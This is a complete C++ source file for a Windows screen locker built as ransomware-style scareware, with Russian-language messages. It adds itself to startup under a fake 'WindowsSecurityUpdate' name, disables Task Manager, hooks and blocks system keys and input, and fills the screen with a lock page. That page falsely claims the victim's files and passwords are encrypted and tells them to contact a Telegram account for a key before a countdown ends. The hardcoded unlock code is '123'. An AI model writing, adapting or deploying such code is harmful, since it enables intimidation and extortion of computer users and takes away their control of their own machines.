#include <windows.h>
#include <string>
#include <cwchar>
#include <vector>
#include <lmcons.h>

#pragma comment(lib, "advapi32.lib")

HWND hMainWnd, hEdit, hLabel, hTimerLabel, hBtn, hInfo1, hInfo2, hInfo3, hWarnLabel;
int secondsLeft = 7200;
bool unlocked = false;
bool showIntro = true;
int introStep = 0; 
HBRUSH hBgBrush;
HHOOK hKeyboardHook;

const wchar_t* regPath = L"Software\\Microsoft\\Windows\\CurrentVersion\\Run";
const wchar_t* appName = L"WindowsSecurityUpdate";

const wchar_t* introText[] = {
    L"> Инициализация протокола...",
    L"> Обход систем защиты... [OK]",
    L"> Шифрование данных пользователя...",
    L"> _ _ _ _ _ _ _ _ _ _ _ _ _ _ _ _",
    L"> W A R N I N G : SYSTEM LOCKED"
};

// Перехват клавиш + логирование обхода
LRESULT CALLBACK LowLevelKeyboardProc(int nCode, WPARAM wParam, LPARAM lParam) {
    if (nCode == HC_ACTION) {
        KBDLLHOOKSTRUCT* pKey = (KBDLLHOOKSTRUCT*)lParam;
        if (wParam == WM_KEYDOWN || wParam == WM_SYSKEYDOWN) {
            bool blocked = false;
            if (pKey->vkCode == VK_LWIN || pKey->vkCode == VK_RWIN) blocked = true;
            if (pKey->vkCode == VK_TAB && (GetAsyncKeyState(VK_MENU) & 0x8000)) blocked = true;
            if (pKey->vkCode == VK_F4 && (GetAsyncKeyState(VK_MENU) & 0x8000)) blocked = true;
            if (pKey->vkCode == VK_ESCAPE && (GetAsyncKeyState(VK_CONTROL) & 0x8000)) blocked = true;

            if (blocked) {
                SetWindowTextW(hWarnLabel, L"Попытка обхода зафиксирована! Данные переданы на сервер.");
                SetTimer(hMainWnd, 4, 3000, NULL); // Таймер на исчезновение предупреждения
                return 1; // Блокируем клавишу
            }
        }
    }
    return CallNextHookEx(hKeyboardHook, nCode, wParam, lParam);
}

void DisableTaskManager() {
    HKEY hKey;
    if (RegOpenKeyExW(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System", 0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
        DWORD val = 1;
        RegSetValueExW(hKey, L"DisableTaskMgr", 0, REG_DWORD, (const BYTE*)&val, sizeof(val));
        RegCloseKey(hKey);
    }
}

void EnableTaskManager() {
    HKEY hKey;
    if (RegOpenKeyExW(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System", 0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
        DWORD val = 0;
        RegSetValueExW(hKey, L"DisableTaskMgr", 0, REG_DWORD, (const BYTE*)&val, sizeof(val));
        RegCloseKey(hKey);
    }
}

// Автозапуск
void AddToStartup() {
    HKEY hKey;
    if (RegOpenKeyExW(HKEY_CURRENT_USER, regPath, 0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
        wchar_t path[MAX_PATH];
        GetModuleFileNameW(NULL, path, MAX_PATH);
        RegSetValueExW(hKey, appName, 0, REG_SZ, (const BYTE*)path, (wcslen(path) + 1) * sizeof(wchar_t));
        RegCloseKey(hKey);
    }
}

void RemoveFromStartup() {
    HKEY hKey;
    if (RegOpenKeyExW(HKEY_CURRENT_USER, regPath, 0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
        RegDeleteValueW(hKey, appName);
        RegCloseKey(hKey);
    }
}

LRESULT CALLBACK WndProc(HWND hwnd, UINT msg, WPARAM wParam, LPARAM lParam) {
    switch (msg) {
    case WM_CREATE: {
        wchar_t username[UNLEN + 1];
        DWORD usernameLen = UNLEN + 1;
        GetUserNameW(username, &usernameLen);
        
        std::wstring greeting = L"Уважаемый ";
        greeting += username;
        greeting += L", ваш компьютер был заблокирован !";

        hLabel = CreateWindowW(L"STATIC", greeting.c_str(), WS_CHILD | SS_CENTER, 0, 0, 0, 0, hwnd, NULL, NULL, NULL);
        hInfo1 = CreateWindowW(L"STATIC", L"Пишите в телеграм @lolpopsqueen для получения ключа дешифровки", WS_CHILD | SS_CENTER, 0, 0, 0, 0, hwnd, NULL, NULL, NULL);
        hInfo2 = CreateWindowW(L"STATIC", L"Попытки обхода не работают, ваши личные файлы, фото и пароли уже зашифрованы.\nНе пытайтесь выключать компьютер. Это приведет к потере данных.", WS_CHILD | SS_CENTER, 0, 0, 0, 0, hwnd, NULL, NULL, NULL);
        hTimerLabel = CreateWindowW(L"STATIC", L"Осталось: 02:00:00", WS_CHILD | SS_CENTER, 0, 0, 0, 0, hwnd, NULL, NULL, NULL);
        hWarnLabel = CreateWindowW(L"STATIC", L"", WS_CHILD | SS_CENTER, 0, 0, 0, 0, hwnd, NULL, NULL, NULL);
        
        hEdit = CreateWindowW(L"EDIT", L"", WS_CHILD | WS_BORDER | ES_PASSWORD | ES_CENTER, 0, 0, 0, 0, hwnd, (HMENU)2, NULL, NULL);
        hBtn = CreateWindowW(L"BUTTON", L"Разблокировать", WS_CHILD | BS_PUSHBUTTON, 0, 0, 0, 0, hwnd, (HMENU)1, NULL, NULL);

        HFONT hFontBig = CreateFontW(36, 0, 0, 0, FW_BOLD, FALSE, FALSE, FALSE, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, CLIP_DEFAULT_PRECIS, CLEARTYPE_QUALITY, DEFAULT_PITCH | FF_DONTCARE, L"Segoe UI");
        HFONT hFontMid = CreateFontW(22, 0, 0, 0, FW_SEMIBOLD, FALSE, FALSE, FALSE, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, CLIP_DEFAULT_PRECIS, CLEARTYPE_QUALITY, DEFAULT_PITCH | FF_DONTCARE, L"Segoe UI");
        HFONT hFontSmall = CreateFontW(18, 0, 0, 0, FW_NORMAL, FALSE, FALSE, FALSE, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, CLIP_DEFAULT_PRECIS, CLEARTYPE_QUALITY, DEFAULT_PITCH | FF_DONTCARE, L"Segoe UI");
        HFONT hFontWarn = CreateFontW(20, 0, 0, 0, FW_BOLD, FALSE, FALSE, FALSE, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, CLIP_DEFAULT_PRECIS, CLEARTYPE_QUALITY, DEFAULT_PITCH | FF_DONTCARE, L"Segoe UI");

        SendMessage(hLabel, WM_SETFONT, (WPARAM)hFontBig, TRUE);
        SendMessage(hInfo1, WM_SETFONT, (WPARAM)hFontMid, TRUE);
        SendMessage(hInfo2, WM_SETFONT, (WPARAM)hFontSmall, TRUE);
        SendMessage(hTimerLabel, WM_SETFONT, (WPARAM)hFontMid, TRUE);
        SendMessage(hWarnLabel, WM_SETFONT, (WPARAM)hFontWarn, TRUE);
        SendMessage(hEdit, WM_SETFONT, (WPARAM)hFontSmall, TRUE);
        SendMessage(hBtn, WM_SETFONT, (WPARAM)hFontSmall, TRUE);
        
        DisableTaskManager();
        AddToStartup(); // Автозапуск
        hKeyboardHook = SetWindowsHookExW(WH_KEYBOARD_LL, LowLevelKeyboardProc, GetModuleHandle(NULL), 0);

        SetTimer(hwnd, 1, 1000, NULL); 
        SetTimer(hwnd, 3, 1000, NULL); 
        break;
    }
    case WM_SIZE: {
        int w = LOWORD(lParam), h = HIWORD(lParam);
        
        SetWindowPos(hLabel, NULL, w/2 - 400, h/2 - 250, 800, 60, SWP_NOZORDER);
        SetWindowPos(hInfo1, NULL, w/2 - 350, h/2 - 160, 700, 30, SWP_NOZORDER);
        SetWindowPos(hInfo2, NULL, w/2 - 400, h/2 - 100, 800, 60, SWP_NOZORDER); // Увеличена высота под \n
        SetWindowPos(hTimerLabel, NULL, w/2 - 150, h/2 + 20, 300, 30, SWP_NOZORDER);
        SetWindowPos(hEdit, NULL, w/2 - 200, h/2 + 70, 400, 40, SWP_NOZORDER);
        SetWindowPos(hBtn, NULL, w/2 - 120, h/2 + 130, 240, 45, SWP_NOZORDER);
        SetWindowPos(hWarnLabel, NULL, w/2 - 300, h/2 + 200, 600, 30, SWP_NOZORDER);
        break;
    }
    case WM_TIMER: {
        if (wParam == 1 && secondsLeft > 0 && !showIntro) {
            secondsLeft--;
            int h = secondsLeft / 3600, m = (secondsLeft % 3600) / 60, s = secondsLeft % 60;
            wchar_t buf[64];
            swprintf_s(buf, 64, L"Осталось: %02d:%02d:%02d", h, m, s);
            SetWindowTextW(hTimerLabel, buf);
        }
        if (wParam == 3 && showIntro) {
            introStep++;
            if (introStep >= 5) {
                KillTimer(hwnd, 3);
                showIntro = false;
                ShowWindow(hLabel, SW_SHOW);
                ShowWindow(hInfo1, SW_SHOW);
                ShowWindow(hInfo2, SW_SHOW);
                ShowWindow(hTimerLabel, SW_SHOW);
                ShowWindow(hEdit, SW_SHOW);
                ShowWindow(hBtn, SW_SHOW);
                SetFocus(hEdit); 
            }
            InvalidateRect(hwnd, NULL, TRUE); 
        }
        if (wParam == 4) { // Исчезновение предупреждения
            KillTimer(hwnd, 4);
            SetWindowTextW(hWarnLabel, L"");
        }
        break;
    }
    case WM_CTLCOLORSTATIC: {
        HDC hdc = (HDC)wParam;
        SetTextColor(hdc, RGB(255, 255, 255));
        SetBkMode(hdc, TRANSPARENT);
        return (LRESULT)GetStockObject(NULL_BRUSH);
    }
    case WM_PAINT: {
        PAINTSTRUCT ps;
        HDC hdc = BeginPaint(hwnd, &ps);
        RECT rect;
        GetClientRect(hwnd, &rect);
        
        if (showIntro) {
            FillRect(hdc, &rect, (HBRUSH)GetStockObject(BLACK_BRUSH));
            SetTextColor(hdc, RGB(0, 255, 0)); 
            SetBkMode(hdc, TRANSPARENT);
            HFONT hFontIntro = CreateFontW(30, 0, 0, 0, FW_BOLD, FALSE, FALSE, FALSE, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, CLIP_DEFAULT_PRECIS, CLEARTYPE_QUALITY, DEFAULT_PITCH | FF_DONTCARE, L"Consolas");
            SelectObject(hdc, hFontIntro);
            
            int startY = rect.bottom / 2 - 100;
            for (int i = 0; i <= introStep; i++) {
                if (i < 5) {
                    RECT textRect = { rect.right / 2 - 300, startY + (i * 40), rect.right / 2 + 300, startY + (i * 40) + 40 };
                    DrawTextW(hdc, introText[i], -1, &textRect, DT_CENTER | DT_VCENTER | DT_SINGLELINE);
                }
            }
            DeleteObject(hFontIntro);
        } else {
            HBRUSH hRedBrush = CreateSolidBrush(RGB(150, 0, 0));
            FillRect(hdc, &rect, hRedBrush);
            DeleteObject(hRedBrush);
            
            SetTextColor(hdc, RGB(255, 200, 200));
            SetBkMode(hdc, TRANSPARENT);
            HFONT hFontCorner = CreateFontW(18, 0, 0, 0, FW_BOLD, FALSE, FALSE, FALSE, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, CLIP_DEFAULT_PRECIS, CLEARTYPE_QUALITY, DEFAULT_PITCH | FF_DONTCARE, L"Consolas");
            SelectObject(hdc, hFontCorner);
            RECT cornerRect = { 20, 20, 600, 50 };
            DrawTextW(hdc, L"SYSTEM_ERROR: SECURITY_BREACH_DETECTED", -1, &cornerRect, DT_LEFT | DT_VCENTER | DT_SINGLELINE);
            DeleteObject(hFontCorner);
        }
        EndPaint(hwnd, &ps);
        break;
    }
    case WM_COMMAND: {
        if (LOWORD(wParam) == 1) {
            wchar_t buf[64];
            GetWindowTextW(hEdit, buf, 64);
            if (wcscmp(buf, L"123") == 0) {
                unlocked = true;
                BlockInput(FALSE);
                EnableTaskManager();
                RemoveFromStartup(); // Отключаем автозапуск
                UnhookWindowsHookEx(hKeyboardHook);
                DestroyWindow(hwnd);
            } else {
                SetWindowTextW(hLabel, L"НЕВЕРНЫЙ ПАРОЛЬ");
                SetWindowTextW(hEdit, L"");
                SetTimer(hwnd, 2, 500, NULL);
            }
        }
        break;
    }
    case WM_KEYDOWN: {
        if (wParam == VK_RETURN) {
            wchar_t buf[64];
            GetWindowTextW(hEdit, buf, 64);
            if (wcscmp(buf, L"123") == 0) {
                unlocked = true;
                BlockInput(FALSE);
                EnableTaskManager();
                RemoveFromStartup();
                UnhookWindowsHookEx(hKeyboardHook);
                DestroyWindow(hwnd);
            } else {
                SetWindowTextW(hLabel, L"НЕВЕРНЫЙ ПАРОЛЬ");
                SetWindowTextW(hEdit, L"");
                SetTimer(hwnd, 2, 500, NULL);
            }
            return 0;
        }
        if (wParam == VK_ESCAPE) return 0;
        break;
    }
    case WM_CLOSE: {
        if (!unlocked) return 0;
        break;
    }
    case WM_DESTROY: {
        EnableTaskManager();
        UnhookWindowsHookEx(hKeyboardHook);
        PostQuitMessage(0);
        break;
    }
    }
    return DefWindowProcW(hwnd, msg, wParam, lParam);
}

int WINAPI WinMain(HINSTANCE hInstance, HINSTANCE hPrevInstance, LPSTR lpCmdLine, int nCmdShow) {
    hBgBrush = CreateSolidBrush(RGB(10, 15, 25));
    WNDCLASSW wc = {0};
    wc.lpfnWndProc = WndProc;
    wc.hInstance = hInstance;
    wc.hbrBackground = hBgBrush;
    wc.lpszClassName = L"LockWindow";
    wc.hCursor = LoadCursor(NULL, IDC_ARROW);
    RegisterClassW(&wc);

    hMainWnd = CreateWindowExW(
        WS_EX_TOPMOST | WS_EX_TOOLWINDOW,
        L"LockWindow", L"Windows Security",
        WS_POPUP | WS_VISIBLE,
        0, 0, GetSystemMetrics(SM_CXSCREEN), GetSystemMetrics(SM_CYSCREEN),
        NULL, NULL, hInstance, NULL
    );

    BlockInput(TRUE);

    MSG msg;
    while (GetMessage(&msg, NULL, 0, 0)) {
        TranslateMessage(&msg);
        DispatchMessage(&msg);
    }
    return 0;
}
